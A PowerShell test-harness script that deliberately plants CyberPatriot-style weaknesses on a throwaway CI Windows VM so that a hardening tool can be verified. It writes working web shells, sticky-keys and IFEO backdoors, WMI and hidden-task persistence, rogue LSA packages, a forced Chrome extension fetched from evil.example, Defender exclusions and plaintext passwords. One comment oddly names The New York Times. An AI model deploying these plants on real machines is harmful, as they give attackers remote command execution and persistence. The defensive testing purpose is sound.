# Plants CyberPatriot-style vulnerabilities on a throwaway GitHub Actions Windows VM.
# Every plant is recorded in out\planted.json so verify.ps1 only checks what really got planted.
$ErrorActionPreference = 'Stop'
$planted = [ordered]@{}
function Plant([string]$name, [scriptblock]$sb) {
    try { & $sb; $planted[$name] = $true; Write-Host "[planted] $name" -ForegroundColor Green }
    catch { $planted[$name] = $false; Write-Host "[FAILED ] $name : $($_.Exception.Message)" -ForegroundColor Yellow }
}
function SetReg([string]$path, [string]$name, $value, [string]$type = 'DWord') {
    if (-not (Test-Path -LiteralPath $path)) { New-Item -Path $path -Force | Out-Null }
    New-ItemProperty -LiteralPath $path -Name $name -Value $value -PropertyType $type -Force | Out-Null
}
New-Item -ItemType Directory -Force -Path out, ([Environment]::GetFolderPath('Desktop')) | Out-Null
$sys32 = "$env:windir\System32"

# ---------- SAFETY FIRST: this VM can be reached from the internet. Block every inbound port a plant opens.
Plant 'safety-block-inbound' {
    New-NetFirewallRule -DisplayName 'CI safety: block inbound test ports' -Direction Inbound -Action Block -Protocol TCP -LocalPort 21,139,445,3389,4444,5985,8086,8099 -Profile Any | Out-Null
    Disable-NetFirewallRule -DisplayGroup 'Remote Desktop' -ErrorAction SilentlyContinue
}
$activeIsDomain = @(Get-NetConnectionProfile | Where-Object { $_.NetworkCategory -eq 'DomainAuthenticated' }).Count -gt 0

# ---------- users
$pw = ConvertTo-SecureString 'Plant!Passw0rd#2026' -AsPlainText -Force
Plant 'user-hacker-admin'   { New-LocalUser -Name hacker -Password $pw | Out-Null; Add-LocalGroupMember -SID 'S-1-5-32-544' -Member hacker }
Plant 'user-svc$-hidden'    { New-LocalUser -Name 'svc$' -Password $pw -Description 'hidden' | Out-Null }
Plant 'user-akim-admin'     { New-LocalUser -Name akim -Password $pw | Out-Null; Add-LocalGroupMember -SID 'S-1-5-32-544' -Member akim }   # only in Administrators, not in Users
Plant 'user-mlee-notadmin'  { New-LocalUser -Name mlee -Password $pw | Out-Null; Add-LocalGroupMember -SID 'S-1-5-32-545' -Member mlee }
Plant 'user-carol-disabled' { New-LocalUser -Name carol -Password $pw -Disabled | Out-Null; Add-LocalGroupMember -SID 'S-1-5-32-545' -Member carol }
Plant 'orphan-admin-sid'    { ([ADSI]"WinNT://$env:COMPUTERNAME/$((Get-LocalGroup -SID 'S-1-5-32-544').Name),group").Add('WinNT://S-1-5-21-1111111111-2222222222-3333333333-1105') }   # breaks Get-LocalGroupMember
Plant 'group-finance'       { New-LocalGroup -Name Finance | Out-Null; Add-LocalGroupMember -Group Finance -Member carol }
Plant 'service-account' {
    New-LocalUser -Name svcacct -Password $pw -PasswordNeverExpires | Out-Null
    sc.exe create acctsvc binPath= "$env:windir\System32\whoami.exe" start= demand obj= '.\svcacct' password= 'Plant!Passw0rd#2026' | Out-Null; if ($LASTEXITCODE -ne 0) { throw "sc exit $LASTEXITCODE" }
    Set-LocalUser -Name mlee -PasswordNeverExpires $true
}
Plant 'guest-enabled'       { Get-LocalUser | Where-Object { $_.SID.Value -like '*-501' } | Enable-LocalUser }

# ---------- account policy + user rights (secedit)
Plant 'weak-policy' {
    $hackerSid = (Get-LocalUser hacker).SID.Value
    $inf = @"
[Unicode]
Unicode=yes
[Version]
signature="`$CHICAGO`$"
Revision=1
[System Access]
MinimumPasswordAge = 0
MaximumPasswordAge = -1
MinimumPasswordLength = 0
PasswordComplexity = 0
PasswordHistorySize = 0
LockoutBadCount = 3
ResetLockoutCount = 30
LockoutDuration = 30
ClearTextPassword = 1
[Privilege Rights]
SeTcbPrivilege = *$hackerSid
SeDebugPrivilege = *S-1-5-32-544,*S-1-1-0
SeTakeOwnershipPrivilege = *S-1-5-32-544,*$hackerSid
SeShutdownPrivilege = *S-1-5-32-544,*S-1-5-32-551,*$hackerSid
"@
    $inf | Set-Content -Path "$env:TEMP\plant.inf" -Encoding Unicode
    secedit /configure /db "$env:TEMP\plant.sdb" /cfg "$env:TEMP\plant.inf" /areas SECURITYPOLICY USER_RIGHTS /quiet | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "secedit exit $LASTEXITCODE" }
}
# A real local Group Policy (what gpedit.msc writes): a registry setting and an audit policy. 'gpupdate /force' applies both again.
Plant 'local-gpo' {
    $gp = "$sys32\GroupPolicy"
    New-Item "$gp\Machine\Microsoft\Windows NT\Audit" -ItemType Directory -Force | Out-Null
    $u = [Text.Encoding]::Unicode; $one = [BitConverter]::GetBytes([uint32]1); $four = [BitConverter]::GetBytes([uint32]4)
    [byte[]]$pol = [Text.Encoding]::ASCII.GetBytes('PReg') + $one + $u.GetBytes("[Software\Policies\Microsoft\Windows\WindowsUpdate`0;DisableWindowsUpdateAccess`0;") + $four + $u.GetBytes(';') + $four + $u.GetBytes(';') + $one + $u.GetBytes(']')
    [IO.File]::WriteAllBytes("$gp\Machine\Registry.pol", $pol)
    "Machine Name,Policy Target,Subcategory,Subcategory GUID,Inclusion Setting,Exclusion Setting,Setting Value`r`n,System,Audit Special Logon,{0cce921b-69ae-11d9-bed3-505054503030},No Auditing,,0" | Set-Content "$gp\Machine\Microsoft\Windows NT\Audit\audit.csv" -Encoding ASCII
    "[General]`r`ngPCMachineExtensionNames=[{35378EAC-683F-11D2-A89A-00C04FBBCFA2}{D02B1F72-3407-48AE-BA88-E8213C6761F1}][{F3CCC681-B74C-4060-9F26-CD84525DCA2A}{0F3F3735-573D-9804-99E4-AB2A69BA5FD4}]`r`nVersion=1" | Set-Content "$gp\gpt.ini" -Encoding ASCII
    gpupdate /target:computer /force | Out-Null
    if ((Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate').DisableWindowsUpdateAccess -ne 1) { throw 'policy was not applied' }
}
Plant 'audit-cleared' {
    auditpol /clear /y | Out-Null; if ($LASTEXITCODE -ne 0) { throw "auditpol exit $LASTEXITCODE" }
    auditpol /set /subcategory:'{0CCE9215-69AE-11D9-BED3-505054503030}' /success:enable /failure:disable | Out-Null   # Logon: Success only
}

# ---------- registry: security options and friends
Plant 'reg-lsa'      { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' 'RestrictAnonymous' 0; SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' 'LmCompatibilityLevel' 2 }
Plant 'reg-uac'      { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' 'EnableLUA' 0; SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' 'DisableCAD' 1 }
Plant 'already-stricter' { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\LDAP' 'LDAPClientIntegrity' 2; SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' 'InactivityTimeoutSecs' 300 }
Plant 'odd-options' {
    SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' 'ForceGuest' 1
    SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters' 'DisablePasswordChange' 1
    SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' 'ProtectionMode' 0
    SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' 'NullSessionShares' ([string[]]'Data') 'MultiString'
    SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services' 'Shadow' 2
}
Plant 'refused-write' {   # nobody may write here, so Harden.ps1 must say FAILED and not "set"
    New-Item 'HKLM:\SOFTWARE\Policies\Microsoft\Edge' -Force | Out-Null
    $acl = Get-Acl 'HKLM:\SOFTWARE\Policies\Microsoft\Edge'
    $acl.AddAccessRule((New-Object Security.AccessControl.RegistryAccessRule('Everyone', 'SetValue', 'Deny'))); Set-Acl 'HKLM:\SOFTWARE\Policies\Microsoft\Edge' $acl
}
Plant 'reg-wdigest'  { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential' 1 }
Plant 'reg-aie'      { SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer' 'AlwaysInstallElevated' 1 }
Plant 'au-disabled'  { SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU' 'NoAutoUpdate' 1 }
Plant 'defender-policy-off' { SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender' 'DisableAntiSpyware' 1 }
Plant 'defender-exclusion'  { Add-MpPreference -ExclusionPath 'C:\Users\Public' }
Plant 'chrome-policy' {
    SetReg 'HKLM:\SOFTWARE\Policies\Google\Chrome' 'SafeBrowsingProtectionLevel' 0
    SetReg 'HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist' '1' 'abcdefghijklmnopabcdefghijklmnop;https://evil.example/update.xml' 'String'
}
Plant 'mrxsmb20-disabled'   { SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\mrxsmb20' 'Start' 4 }
Plant 'workstation-disabled' { Set-Service LanmanWorkstation -StartupType Disabled }
Plant 'fw-domain-off' {
    if ($activeIsDomain) { throw 'Domain profile is the active one; not turning it off on an internet-facing VM' }
    Set-NetFirewallProfile -Profile Domain -Enabled False -DefaultInboundAction Allow
    SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\WindowsFirewall\DomainProfile' 'EnableFirewall' 0
    SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\WindowsFirewall\DomainProfile' 'DefaultInboundAction' 0
}
Plant 'telnet-client' { if ((Get-WindowsOptionalFeature -Online -FeatureName TelnetClient).State -ne 'Enabled') { throw 'TelnetClient not enabled' } }

# ---------- persistence / malware
Plant 'ifeo-utilman' { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe' 'Debugger' "$sys32\cmd.exe" 'String' }
Plant 'sethc-replaced' {
    takeown /f "$sys32\sethc.exe" | Out-Null
    icacls "$sys32\sethc.exe" /grant '*S-1-5-32-544:F' | Out-Null
    Copy-Item "$sys32\cmd.exe" "$sys32\sethc.exe" -Force
    if ((Get-FileHash "$sys32\sethc.exe").Hash -ne (Get-FileHash "$sys32\cmd.exe").Hash) { throw 'copy did not stick' }
}
Plant 'winlogon-shell' { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' 'Shell' 'explorer.exe, C:\Users\Public\up.exe' 'String' }
Plant 'lsa-notification' {
    $k = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
    $cur = @((Get-ItemProperty -LiteralPath $k).'Notification Packages')
    SetReg $k 'Notification Packages' ([string[]]($cur + 'evilpw')) 'MultiString'
}
Plant 'lsa-package' {
    $k = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
    SetReg $k 'Security Packages' ([string[]](@((Get-ItemProperty -LiteralPath $k).'Security Packages') + 'evilssp')) 'MultiString'
}
Plant 'svc-dll' {
    sc.exe create dllsvc binPath= "$sys32\svchost.exe -k netsvcs" type= share start= demand | Out-Null; if ($LASTEXITCODE -ne 0) { throw "sc exit $LASTEXITCODE" }
    SetReg 'HKLM:\SYSTEM\CurrentControlSet\Services\dllsvc\Parameters' 'ServiceDll' 'C:\ProgramData\evil.dll' 'ExpandString'
}
Plant 'policies-run' { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run' 'PolUp' 'C:\Users\Public\up2.exe' 'String' }
Plant 'task-in-microsoft' {
    Register-ScheduledTask -TaskPath '\Microsoft\Windows\Defrag\' -TaskName 'ScheduledDefragX' -Action (New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-w hidden -enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAxAA==') -Trigger (New-ScheduledTaskTrigger -Daily -At 5am) | Out-Null
}
Plant 'run-key' { SetReg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' 'Updater' 'C:\Users\Public\up.exe' 'String' }
Plant 'task-updater' {
    Register-ScheduledTask -TaskName 'Updater' -Action (New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-w hidden -c "Write-Output planted"') -Trigger (New-ScheduledTaskTrigger -Daily -At 3am) | Out-Null
}
Plant 'task-hidden' {
    Register-ScheduledTask -TaskName 'GhostTask' -Action (New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c echo ghost') -Trigger (New-ScheduledTaskTrigger -Daily -At 4am) | Out-Null
    # Removing the SD value hides the task (Tarrask). TaskCache belongs to SYSTEM, so do it from a SYSTEM task.
    $act = New-ScheduledTaskAction -Execute 'reg.exe' -Argument 'delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\GhostTask" /v SD /f'
    Register-ScheduledTask -TaskName 'CIHideIt' -Action $act -User 'SYSTEM' -RunLevel Highest | Out-Null
    Start-ScheduledTask -TaskName 'CIHideIt'; Start-Sleep -Seconds 6
    Unregister-ScheduledTask -TaskName 'CIHideIt' -Confirm:$false
    $sd = (Get-Item 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\GhostTask').GetValue('SD', $null)
    if ($sd) { throw 'SD value still present' }
}
Plant 'wmi-persistence' {
    $f = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{ Name = 'EvilFilter'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'; Query = "SELECT * FROM __InstanceModificationEvent WITHIN 600 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'" }
    $c = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{ Name = 'EvilConsumer'; CommandLineTemplate = 'cmd.exe /c echo wmi > C:\Windows\Temp\wmi.txt' }
    Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{ Filter = $f; Consumer = $c } | Out-Null
}
Plant 'portproxy' { netsh interface portproxy add v4tov4 listenport=4444 listenaddress=0.0.0.0 connectport=3389 connectaddress=10.6.6.6 | Out-Null; if ($LASTEXITCODE -ne 0) { throw "netsh exit $LASTEXITCODE" } }
Plant 'hosts-entry' { Add-Content -Path "$sys32\drivers\etc\hosts" -Value "`r`n10.6.6.6 windowsupdate.microsoft.com" }
Plant 'share-everyone' { New-Item -ItemType Directory -Force C:\Data | Out-Null; New-SmbShare -Name Data -Path C:\Data -FullAccess Everyone | Out-Null }
Plant 'svc-backdoor'  { sc.exe create backdoor binPath= "$sys32\cmd.exe /c echo backdoor" start= demand | Out-Null; if ($LASTEXITCODE -ne 0) { throw "sc exit $LASTEXITCODE" } }
Plant 'svc-unquoted' {
    New-Item -ItemType Directory -Force 'C:\Program Files\Cool Service' | Out-Null
    Copy-Item "$sys32\whoami.exe" 'C:\Program Files\Cool Service\svc.exe' -Force
    sc.exe create coolsvc binPath= 'C:\Program Files\Cool Service\svc.exe -run' start= demand | Out-Null; if ($LASTEXITCODE -ne 0) { throw "sc exit $LASTEXITCODE" }
}
Plant 'svc-hidden' {
    sc.exe create evilsvc binPath= 'C:\ProgramData\x.exe' start= demand | Out-Null
    sc.exe sdset evilsvc 'D:(D;;DCLCWPDTSD;;;IU)(D;;DCLCWPDTSD;;;SU)(D;;DCLCWPDTSD;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)S:(AU;FA;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;WD)' | Out-Null
    if (Get-Service evilsvc -ErrorAction SilentlyContinue) { throw 'service still visible to Get-Service' }
}
Plant 'svc-locked' {
    sc.exe create lockedsvc binPath= "$sys32\whoami.exe" start= demand | Out-Null
    sc.exe sdset lockedsvc 'D:(D;;WPDTSD;;;BA)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;IU)' | Out-Null
    if ($LASTEXITCODE -ne 0) { throw "sc exit $LASTEXITCODE" }
}
Plant 'driver-folder-exe' { Copy-Item "$sys32\whoami.exe" "$sys32\drivers\dwm.exe" -Force }
Plant 'tool-nc'  { Copy-Item "$sys32\whoami.exe" 'C:\Users\Public\nc.exe' -Force }
Plant 'media-mp3' { New-Item -ItemType Directory -Force 'C:\Users\Public\Music' | Out-Null; Set-Content 'C:\Users\Public\Music\song.mp3' 'not really audio' }
Plant 'ads' {
    New-Item -ItemType Directory -Force 'C:\Users\Public\Documents' | Out-Null
    Set-Content 'C:\Users\Public\Documents\notes.txt' 'hello'
    Set-Content -Path 'C:\Users\Public\Documents\notes.txt' -Stream 'hidden' -Value 'password: hunter2'
}
Plant 'harmless-names' { New-Item -ItemType Directory -Force C:\Harmless | Out-Null; Set-Content C:\Harmless\ssh-keygen.exe 'x'; Set-Content C:\Harmless\cryptcatsvc.dll 'x' }
Plant 'live-shell' { Start-Process cmd.exe -ArgumentList '/c ping -n 1200 127.0.0.1 > nul' -WindowStyle Hidden }

# ---------- added after the code review
Plant 'autologon' {
    $w = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
    SetReg $w 'AutoAdminLogon' '1' 'String'; SetReg $w 'DefaultUserName' 'mlee' 'String'; SetReg $w 'DefaultPassword' 'Plain!Text1' 'String'
}
Plant 'winrm-basic' {
    SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WinRM\Service' 'AllowBasic' 1
    SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\WinRM\Service' 'AllowUnencryptedTraffic' 1
}
Plant 'share-users-change' { New-Item -ItemType Directory -Force C:\Data2 | Out-Null; New-SmbShare -Name Data2 -Path C:\Data2 -ChangeAccess 'BUILTIN\Users' | Out-Null }
Plant 'rdp-nla-policy-off' { SetReg 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services' 'UserAuthentication' 0 }
Plant 'asr-one-disabled' {
    $have = @((Get-MpPreference).AttackSurfaceReductionRules_Ids) | Where-Object { $_ }
    if ($have.Count -gt 0) { throw "image already has $($have.Count) ASR rule(s); the single-rule case cannot be tested" }
    Add-MpPreference -AttackSurfaceReductionRules_Ids '9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2' -AttackSurfaceReductionRules_Actions Disabled
}
Plant 'exclusion-whole-drive' { Add-MpPreference -ExclusionPath 'C:\' }
Plant 'root-file' { Set-Content 'C:\passwords.txt' 'admin:Summer2024!' }

# ---------- IIS + FTP
Plant 'iis-weak' {
    Import-Module WebAdministration
    $s = 'IIS:\Sites\Default Web Site'
    Set-WebConfigurationProperty -Filter /system.webServer/directoryBrowse -Name enabled -Value $true -PSPath $s
    Set-WebConfigurationProperty -Filter /system.webServer/httpErrors -Name errorMode -Value 'Detailed' -PSPath $s
    Set-ItemProperty $s -Name logFile.enabled -Value $false
    Set-ItemProperty 'IIS:\AppPools\DefaultAppPool' -Name processModel.identityType -Value LocalSystem
    Set-Content 'C:\inetpub\wwwroot\phpinfo.php' '<?php phpinfo(); ?>'
    Set-Content 'C:\inetpub\wwwroot\shell.aspx' '<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe", Request["c"]); %>'
    Set-Content 'C:\inetpub\wwwroot\s.php' '<?php system($_GET["cmd"]); ?>'
    Set-Content 'C:\inetpub\wwwroot\harmless.php' '<?php $db->exec("SELECT 1"); echo htmlspecialchars($_GET["q"]); ?>'
    New-Item -ItemType Directory -Force C:\sites\second | Out-Null   # a site outside the usual folders
    New-Website -Name 'CI second' -Port 8099 -PhysicalPath C:\sites\second | Out-Null
    Set-Content 'C:\sites\second\x.phtml' '<?php $_POST["a"]($_POST["b"]); ?>'
}
Plant 'ftp-anonymous' {
    Import-Module WebAdministration
    New-Item -ItemType Directory -Force 'C:\inetpub\ftproot' | Out-Null
    New-WebFtpSite -Name 'CI FTP' -Port 21 -PhysicalPath 'C:\inetpub\ftproot' -Force | Out-Null
    Set-ItemProperty 'IIS:\Sites\CI FTP' -Name ftpServer.security.authentication.anonymousAuthentication.enabled -Value $true
}

# ---------- DNS
Plant 'dns-weak' {
    Add-DnsServerPrimaryZone -Name 'cp.test' -ZoneFile 'cp.test.dns' -DynamicUpdate NonsecureAndSecure
    Set-DnsServerPrimaryZone -Name 'cp.test' -SecureSecondaries TransferAnyServer
    Set-DnsServerCache -PollutionProtection $false
}

Plant 'site-old-password' {
    # The New York Times: a web site that signs visitors in as a normal user, whose password is 90 days old. A new 60-day limit expires it at once.
    Import-Module WebAdministration
    Set-Date (Get-Date).AddDays(-90) | Out-Null
    try { New-LocalUser -Name webuser -Password $pw | Out-Null } finally { Set-Date (Get-Date).AddDays(90) | Out-Null }
    Add-LocalGroupMember -SID 'S-1-5-32-545' -Member webuser -ErrorAction SilentlyContinue
    New-Item -ItemType Directory -Force C:\inetpub\oldpw | Out-Null; Set-Content C:\inetpub\oldpw\index.html '<h1>news</h1>'
    New-WebAppPool CI_OldPw | Out-Null; New-Website -Name 'CI OldPw' -Port 8086 -PhysicalPath C:\inetpub\oldpw -ApplicationPool CI_OldPw | Out-Null
    $f = 'system.webServer/security/authentication/anonymousAuthentication'
    foreach ($v in @('userName', 'webuser'), @('password', 'Plant!Passw0rd#2026')) { Set-WebConfigurationProperty -PSPath 'MACHINE/WEBROOT/APPHOST' -Location 'CI OldPw' -Filter $f -Name $v[0] -Value $v[1] }
    Start-Sleep 3
    if ((Invoke-WebRequest http://localhost:8086/ -UseBasicParsing).StatusCode -ne 200) { throw 'the site does not work' }
    if (((Get-Date) - (Get-LocalUser webuser).PasswordLastSet).TotalDays -lt 80) { throw 'the password is not old' }
}
Plant 'old-password-user' {   # an ordinary user with an old password: this one must expire
    Set-Date (Get-Date).AddDays(-90) | Out-Null
    try { New-LocalUser -Name olduser -Password $pw | Out-Null } finally { Set-Date (Get-Date).AddDays(90) | Out-Null }
}

$planted | ConvertTo-Json | Set-Content out\planted.json
$ok = @($planted.Values | Where-Object { $_ }).Count
Write-Host "`nPlanted $ok of $($planted.Count)" -ForegroundColor Cyan
